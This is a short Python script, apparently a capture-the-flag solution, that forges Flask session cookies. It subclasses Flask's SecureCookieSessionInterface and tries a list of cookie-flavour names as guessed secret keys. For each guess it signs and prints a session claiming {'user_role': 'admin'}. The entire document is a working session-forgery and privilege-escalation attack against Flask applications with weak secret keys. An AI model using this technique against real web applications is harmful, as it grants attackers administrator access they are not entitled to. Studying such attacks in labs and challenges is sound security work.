from flask.sessions import SecureCookieSessionInterface

class SimpleSecureCookieSessionInterface(SecureCookieSessionInterface):
    def get_signing_serializer(self, secret_key):
        if secret_key is not None:
            return super().get_signing_serializer(secret_key)

cookie_names = [
    "snickerdoodle", "chocolate chip", "oatmeal raisin", "gingersnap",
    "shortbread", "peanut butter", "whoopie pie", "sugar", "molasses",
    "kiss", "biscotti", "butter", "spritz", "snowball", "drop", "thumbprint",
    "pinwheel", "wafer", "macaroon", "fortune", "crinkle", "icebox",
    "gingerbread", "tassie", "lebkuchen", "macaron", "black and white",
    "white chocolate macadamia"
]

for secret in cookie_names:
    session_interface = SimpleSecureCookieSessionInterface()
    serializer = session_interface.get_signing_serializer(secret)
    session_cookie = serializer.dumps({'user_role': 'admin'})
    print(f'Trying secret {secret}: {session_cookie}')
